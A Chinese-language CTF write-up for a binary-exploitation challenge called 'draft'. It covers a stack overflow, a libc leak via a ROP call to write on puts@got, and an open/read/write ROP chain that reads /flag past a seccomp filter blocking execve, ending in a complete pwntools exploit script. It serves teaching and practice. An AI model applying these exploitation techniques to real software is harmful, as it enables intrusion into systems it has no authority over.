# draft 题解

这题看着像个普通记事本，贴一段长的就露馅了。

## 附件

```
$ checksec --file=draft
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x3fe000)
    RUNPATH:    b'.'
    Stripped:   No
```

没 canary，栈随便写；NX 开着，不能塞 shellcode，得 ROP。这题没 strip，`vuln`、`setup_seccomp` 这些函数名都在。

![checksec](images/01-checksec.png)

*图 1*

正常记一条：

```
笔记 v0.9  ·  离线 · 单文件
每次保存都会自动做一次内容校验。

要记点什么？写完回车保存：
note> 买牛奶

[保存] 已写入 ./notes/draft.note
[诊断] 校验通过，草稿已归档。
```

粘一大段：

```
note> AAAAAAAA...（超过 0x40）

[保存] 已写入 ./notes/draft.note
[诊断] 超出缓冲区，校验失败，转储现场：
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
```

超过 `0x40` 就走告警分支，把缓冲区前 `0x40` 字节吐出来，然后崩。Ghidra 里这个函数是：

```c
void vuln(void)
{
  undefined1 local_58 [72];
  ssize_t local_10;

  puts("要记点什么？写完回车保存：");
  printf("note> ");
  local_10 = read(0,local_58,0x200);
  puts("");
  print_saved();

  if (local_10 < 0x41) {
    print_diag_ok();
  }
  else {
    print_diag_overflow();
    write(1,local_58,0x40);
    puts("");
  }
  return;
}
```

`local_58` 是缓冲区，`local_10` 是 `read` 的返回值。超过 0x40 走 else，`write(1, buf, 0x40)` 之后再补一个换行。

写 exp 时注意：告警分支固定输出 0x40 字节现场 + 一个换行，这两个都得先吃掉，不然后面解析全错位。

## 偏移是 88，不是 72

反汇编里 `read` 写的是 `rbp-0x50` 那块，不是 `rbp-0x40`。多了个 `ssize_t n` 局部变量，编译器把 `buf` 挪到了 `rbp-0x50`，`n` 放在 `rbp-0x8`：

```
4012dd: push   %rbp
4012e1: sub    $0x50,%rsp
401308: lea    -0x50(%rbp),%rax
401319: call   read@plt
40131e: mov    %rax,-0x8(%rbp)     # n
...
40136f: leave
401370: ret
```

所以偏移是 `0x50 + 8 = 88`。

## 沙箱：execve 被禁

程序里没有 `system`：

```
$ objdump -R draft | grep -Ei 'system|execve|open'
（空）
```

就算从 libc 算出 `system` 也没用，`setup_seccomp` 把 `execve` 直接 kill：

```c
BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, __NR_execve, 0, 1),
BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_KILL_PROCESS),
```

只能走 ORW：`open` → `read` → `write`。

## 先泄 libc

程序调过 `puts`，GOT 里就是 libc 里 `puts` 的真实地址。用 ROP 调一次 `write(1, puts@got, 8)`：

```
padding(88) + pop_rdi + 1
            + pop_rsi + puts@got
            + pop_rdx + 8
            + write@plt
            + main
```

用 `write` 不用 `puts`：`puts` 遇到 `\x00` 就停，libc 地址里随机一个 `0x00` / `0x0a` 就把泄漏截短了。`write` 按长度输出，正好 8 字节。

```
$ ROPgadget --binary draft | grep -E 'pop (rdi|rsi|rdx)'
0x0000000000401176 : pop rdi ; ret
0x0000000000401180 : pop rdx ; ret
0x000000000040117b : pop rsi ; ret

$ objdump -d draft | grep -E '<(puts|write)@plt>:'
0000000000401030 <puts@plt>:
0000000000401040 <write@plt>:

$ objdump -R draft | grep puts
0000000000404000 R_X86_64_JUMP_SLOT  puts@GLIBC_2.2.5
```

![gadget](images/02-gadget.png)

*图 2*

泄漏在「转储现场」那行后面：

```python
io.recvuntil("[诊断] 超出缓冲区，校验失败，转储现场：".encode())
io.recvn(0x40)
io.recvline()
leak = u64(io.recvn(8))
libc.address = leak - libc.symbols['puts']
```

![leak](images/03-leak.png)

*图 3*

## ORW

```
padding(88)
+ pop_rdi + 0
+ pop_rsi + scratch
+ pop_rdx + 6
+ read              # read(0, scratch, 6)，写入 "/flag\0"
+ pop_rdi + scratch
+ pop_rsi + 0
+ pop_rdx + 0
+ open              # open("/flag", 0)
+ pop_rdi + 3
+ pop_rsi + scratch
+ pop_rdx + 0x100
+ read              # read(3, scratch, 0x100)
+ pop_rdi + 1
+ pop_rsi + scratch
+ pop_rdx + 0x100
+ write             # write(1, scratch, 0x100)
+ pop_rdi + 0
+ exit
```

暂存区用 `0x404800`，在 `.bss` 那一页里，可写。`open` 正常返回 3。

路径千万别用 `sendline`：`"/flag\n"` 里带换行，`open` 直接失败。要 `send(b"/flag\x00")`，正好 6 字节。

第二次溢出同样会先转储 0x40 字节，发完 payload 也要先吃掉再发路径。

## exp

```python
import time
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

BIN = './draft'
LIB = './libc.so.6'

elf = ELF(BIN, checksec=False)
libc = ELF(LIB, checksec=False)

POP_RDI = 0x401176
POP_RSI = 0x40117B
POP_RDX = 0x401180
OFFSET = 0x50 + 8
SCRATCH = 0x404800

PUTS_GOT = elf.got['puts']
WRITE_PLT = elf.plt['write']
MAIN = 0x401371

PROMPT = "note> ".encode()
DIAG = "[诊断] 超出缓冲区，校验失败，转储现场：".encode()


def start():
    if args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(BIN)


def recv_dump(io):
    io.recvn(0x40)
    io.recvline()


io = start()
io.recvuntil(PROMPT)

payload = b'A' * OFFSET
payload += p64(POP_RDI) + p64(1)
payload += p64(POP_RSI) + p64(PUTS_GOT)
payload += p64(POP_RDX) + p64(8)
payload += p64(WRITE_PLT)
payload += p64(MAIN)
io.sendline(payload)

io.recvuntil(DIAG)
recv_dump(io)
libc.address = u64(io.recvn(8)) - libc.symbols['puts']
log.success(f"libc base = {hex(libc.address)}")

OPEN = libc.symbols['open']
READ = libc.symbols['read']
WRITE = libc.symbols['write']

io.recvuntil(PROMPT)

rop = b'A' * OFFSET
rop += p64(POP_RDI) + p64(0)
rop += p64(POP_RSI) + p64(SCRATCH)
rop += p64(POP_RDX) + p64(6)
rop += p64(READ)
rop += p64(POP_RDI) + p64(SCRATCH)
rop += p64(POP_RSI) + p64(0)
rop += p64(POP_RDX) + p64(0)
rop += p64(OPEN)
rop += p64(POP_RDI) + p64(3)
rop += p64(POP_RSI) + p64(SCRATCH)
rop += p64(POP_RDX) + p64(0x100)
rop += p64(READ)
rop += p64(POP_RDI) + p64(1)
rop += p64(POP_RSI) + p64(SCRATCH)
rop += p64(POP_RDX) + p64(0x100)
rop += p64(WRITE)
rop += p64(POP_RDI) + p64(0)
rop += p64(libc.symbols['exit'])

io.sendline(rop)
io.recvuntil(DIAG)
recv_dump(io)
io.send(b"/flag\x00")

print(io.recvall(timeout=3).decode(errors="replace"), end='')
```

## 跑一下

```
$ cd source && python3 ../writeup/solve.py
[+] puts leak = 0x7465400a3e10
[+] libc base = 0x746540023000

flag{local_test_flag}
```

![getshell](images/04-getshell.png)

*图 4*

回跳 `main` 这步不能省：泄完 libc 程序就返回了，没有第二次机会。
